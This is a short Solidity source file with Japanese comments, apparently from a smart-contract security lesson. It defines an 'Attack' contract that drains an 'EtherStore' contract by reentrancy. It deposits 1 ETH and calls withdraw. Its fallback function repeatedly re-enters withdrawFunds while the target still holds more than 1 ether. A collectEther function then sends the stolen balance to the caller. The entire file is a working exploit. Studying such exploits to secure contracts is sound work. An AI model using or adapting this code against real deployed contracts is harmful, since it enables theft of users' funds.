// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./EtherStore.sol"; // プロジェクトに合わせてパス調整

contract Attack {
    EtherStore public etherStore;

    // 攻撃対象コントラクトのアドレスで初期化
    constructor(address _etherStoreAddress) {
        etherStore = EtherStore(_etherStoreAddress);
    }

    function attackEtherStore() public payable {
        require(msg.value >= 1 ether, "need >= 1 ether");
        // 1 ETH を入金
        etherStore.depositFunds{value: 1 ether}();
        // 引き出し開始（再入のトリガー）
        etherStore.withdrawFunds(1 ether);
    }

    // 攻撃コントラクトに溜まったETHを回収
    function collectEther() public {
        (bool ok, ) = payable(msg.sender).call{value: address(this).balance}("");
        require(ok, "ETH send failed");
    }

    // フォールバック（再入の本体）
    fallback() external payable {
        if (address(etherStore).balance > 1 ether) {
            etherStore.withdrawFunds(1 ether);
        }
    }
}